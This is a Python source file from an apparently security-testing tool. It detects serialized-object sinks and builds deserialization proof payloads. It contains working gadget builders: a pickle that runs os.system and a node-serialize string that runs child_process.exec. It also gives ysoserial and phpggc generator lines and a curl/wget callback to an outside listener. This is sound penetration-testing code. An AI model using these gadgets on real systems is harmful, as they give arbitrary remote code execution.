#------------------------------------------------------------------------------
# Wyrm — wyrm/security/deser.py
# Part of Wyrm, the privacy & security browser by ByKh R&D Group (https://bykh.org)
# Copyright (c) 2023-present ByKh R&D Group. Licensed under the MIT License (see LICENSE).
# Authors: Kim, Oda, Kwan, Naly
#------------------------------------------------------------------------------
"""Insecure-deserialization sink detection.

The first step of a deserialization finding is spotting a serialized object crossing the wire — a cookie, a hidden
field, a header, a body. This identifies the blob (raw or base64) and the platform, so the panel knows which
gadget-chain family (ysoserial / phpggc / ysoserial.net) a *benign* proof would use. Detection only — building and
firing a gadget is a separate, opt-in, OOB-confirmed step; we never deserialize or execute anything here.

Pure and fully unit-tested: :func:`detect_serialized` takes bytes or a string and returns the format or None.
"""
from __future__ import annotations

import base64
import re

_PHP_RE = re.compile(r'^(O:\d+:"|a:\d+:\{|s:\d+:"|b:[01];|i:\d+;)')


def _probe(raw: bytes):
    """Identify a serialized blob from its magic bytes / structure. Returns (format, description) or None."""
    if raw[:2] == b"\xac\xed":                       # Java object stream magic (0xACED)
        return ("java", "serialized Java object stream (readObject sink)")
    if raw[:9] == b"\x00\x01\x00\x00\x00\xff\xff\xff\xff" or raw[:4] == b"\x00\x01\x00\x00":
        return ("dotnet", ".NET BinaryFormatter / serialization stream")
    if raw[:1] == b"\x80" and raw[1:2] in (b"\x02", b"\x03", b"\x04", b"\x05"):
        return ("python_pickle", "Python pickle (protocol 2–5)")
    if raw[:2] == b"\x04\x08":                        # Ruby Marshal version 4.8
        return ("ruby_marshal", "Ruby Marshal stream")
    try:
        s = raw.decode("latin-1")
    except Exception:  # noqa: BLE001
        s = ""
    if _PHP_RE.match(s):
        return ("php", "PHP serialized data (unserialize sink)")
    if "_$$ND_FUNC$$_" in s:
        return ("nodejs", "Node.js node-serialize function (RCE on unserialize)")
    return None


def detect_serialized(value) -> dict | None:
    """Identify a serialized-object blob and the likely platform — the sink an insecure-deserialization gadget
    would land in. Accepts raw ``bytes`` or a ``str`` (also tries base64-decoding a string). Returns
    ``{"format", "desc", "encoded"}`` (encoded = 'raw' or 'base64'), or None if it isn't a recognised blob."""
    if value is None:
        return None
    raw = value.encode("latin-1", "ignore") if isinstance(value, str) else bytes(value)
    if not raw:
        return None
    hit = _probe(raw)
    if hit:
        return {"format": hit[0], "desc": hit[1], "encoded": "raw"}
    if isinstance(value, str):                        # a serialized blob is usually base64 on the wire
        try:
            dec = base64.b64decode(value.strip(), validate=False)
        except Exception:  # noqa: BLE001
            dec = b""
        hit = _probe(dec) if dec else None
        if hit:
            return {"format": hit[0], "desc": hit[1], "encoded": "base64"}
    return None


# --------------------------------------------------------------------------------------------------
# Step 2: a BENIGN, OOB-confirmed proof of impact.
#
# A deserialization finding is only real when the sink actually runs attacker-controlled code. Wyrm proves
# that non-destructively: the gadget's command is a single HTTP GET to Wyrm's own OOB listener (a unique
# token URL). A hit on that URL means the blob was deserialized and our code ran — remote code execution —
# while the payload reads nothing, writes nothing and deletes nothing on the target. Scope-gated and opt-in
# in the panel; this module only builds the bytes and reads the verdict (never deserializes/executes).
# --------------------------------------------------------------------------------------------------

#: Formats Wyrm can craft a working proof gadget for itself (the rest need an external gadget tool).
NATIVE_FORMATS = ("python_pickle", "nodejs")

#: External gadget-chain tool per platform: (tool name, a generator command line with {cmd} substituted).
#: Wyrm can't bundle these gadget classes (they're language runtimes / large payload DBs), so it hands you
#: the exact command to produce the blob, with the benign OOB command already filled in.
GADGET_TOOLS = {
    "java":         ("ysoserial", 'java -jar ysoserial.jar CommonsCollections6 "{cmd}" | base64 -w0'),
    "php":          ("phpggc", 'phpggc -b Monolog/RCE1 system "{cmd}"'),
    "dotnet":       ("ysoserial.net", 'ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "{cmd}" -o base64'),
    "ruby_marshal": ("Universal Ruby gadget", '# Universal Deserialisation Gadget — set the command to: {cmd}'),
}


def oob_command(url: str) -> str:
    """A benign proof command: fetch the OOB `url` so a single callback confirms code execution. It makes one
    HTTP GET and nothing else — no file read/write, no shell beyond the fetch. `curl` with a `wget` fallback
    covers most Unix targets."""
    u = (url or "").replace("'", "").replace('"', "").replace("`", "").strip()
    return f"curl -s {u} || wget -qO- {u}"


def python_pickle_payload(cmd: str, b64: bool = True):
    """A Python pickle whose ``__reduce__`` runs `cmd` via ``os.system`` when the blob is unpickled. Building it
    does NOT execute anything (``pickle.dumps`` only serializes the reduce tuple). base64 is what goes on the
    wire; pass ``b64=False`` for the raw bytes."""
    import os
    import pickle

    class _R:
        def __reduce__(self):
            return (os.system, (cmd,))

    data = pickle.dumps(_R())
    return base64.b64encode(data).decode() if b64 else data


def node_serialize_payload(cmd: str) -> str:
    """A node-serialize payload: an immediately-invoked function (`_$$ND_FUNC$$_`) that runs `cmd` via
    child_process.exec the moment the object is unserialize()d."""
    esc = cmd.replace("\\", "\\\\").replace("'", "\\'")
    return ('{"wyrm":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\''
            + esc + '\')}()"}')


def proof_payload(fmt: str, oob_url: str) -> dict:
    """Build a benign, OOB-confirmed deserialization proof for `fmt`, with the gadget's command set to fetch
    `oob_url`. Returns a dict:

      - always: ``format``, ``cmd`` (the benign command), ``note``
      - native formats (``ready=True``): ``blob`` (send-ready), ``encoded`` ('base64' | 'raw')
      - external formats (``ready=False``): ``tool`` + ``generator`` (the command line to make the blob)
    """
    cmd = oob_command(oob_url)
    if fmt == "python_pickle":
        return {"format": fmt, "cmd": cmd, "ready": True, "encoded": "base64",
                "blob": python_pickle_payload(cmd),
                "note": "Python pickle gadget — os.system via __reduce__ (targets a POSIX host)."}
    if fmt == "nodejs":
        return {"format": fmt, "cmd": cmd, "ready": True, "encoded": "raw",
                "blob": node_serialize_payload(cmd),
                "note": "node-serialize function gadget — runs on unserialize()."}
    tool, gen = GADGET_TOOLS.get(fmt, (None, None))
    if tool:
        return {"format": fmt, "cmd": cmd, "ready": False, "tool": tool, "generator": gen.format(cmd=cmd),
                "note": (f"Wyrm can't craft a {fmt} gadget chain itself — run {tool} with the command above to "
                         "produce the blob, paste it back, then send. The gadget family must match a library on "
                         "the target.")}
    return {"format": fmt, "cmd": cmd, "ready": False, "tool": None, "generator": None,
            "note": "Unrecognised format — detect the blob first."}


def verdict(oob_hit: bool) -> dict:
    """The proof is confirmed only when Wyrm's OOB listener saw the callback token."""
    return {"confirmed": bool(oob_hit),
            "detail": ("Callback received — the serialized blob was deserialized and our command ran: remote "
                       "code execution confirmed." if oob_hit else
                       "No callback yet. The sink may not deserialize this input, the gadget family may not "
                       "match the target's libraries, or the target can't reach your OOB listener.")}
